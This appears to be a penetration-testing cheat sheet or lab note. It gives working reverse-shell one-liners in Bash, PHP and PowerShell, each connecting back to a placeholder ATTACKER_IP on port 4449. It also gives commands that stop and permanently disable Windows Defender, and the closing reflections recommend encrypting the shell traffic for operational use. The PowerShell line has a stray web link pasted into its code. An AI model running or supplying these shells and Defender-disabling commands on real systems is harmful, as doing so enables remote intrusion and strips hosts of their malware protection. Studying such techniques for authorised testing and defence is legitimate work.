# Reverse Shell Techniques and Windows Defender Mitigation
## Reverse Shell Execution Methods
## Bash Reverse Shell
Tested on Rocky Linux 8.5 using native Bash:


/bin/bash -i >& /dev/tcp/ATTACKER_IP/4449 0>&1
This creates an interactive Bash session over TCP. Traffic analysis shows cleartext command transmission, making it detectable by packet inspection.

## PHP Reverse Shell
For web server targets:

php -r '$sock=fsockopen("ATTACKER_IP",4449);exec("/bin/sh -i <&3 >&3 2>&3");'
Requires PHP CLI access and works best with dedicated scripts like pentestmonkey's PHP reverse shell.

## PowerShell Reverse Shell
Windows implementation bypasses some egress filters:

powershell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4449);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&[1](https://www.acunetix.com/blog/web-security-zone/what-is-reverse-shell/) | Out-String);$sendback2=$sendback+'PS '+(pwd).Path+'> ';$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

## Disabling Windows Defender
### Prerequisite: Disable Tamper Protection via:
Windows Security > Virus & Threat Protection > Manage Settings

## PowerShell Commands:

`# Temporary disable (until reboot)
`
`Set-MpPreference -DisableRealtimeMonitoring $true
`

`# Permanent service stop (requires admin)
`
`sc stop WinDefend
`
`sc config WinDefend start=disabled`

Full deactivation requires SYSTEM-level privileges and registry modifications.

## Key Challenges and Reflections
Defender Evasion: Initial PowerShell reverse shells were blocked until real-time protection was fully disabled through both GUI and CLI methods.

Privilege Escalation: Service control commands (sc) required administrative rights, complicating automation in penetration testing scenarios.

Traffic Detection: Unencrypted reverse shell traffic (visible in Wireshark TCP streams) emphasizes the need for encryption in operational use.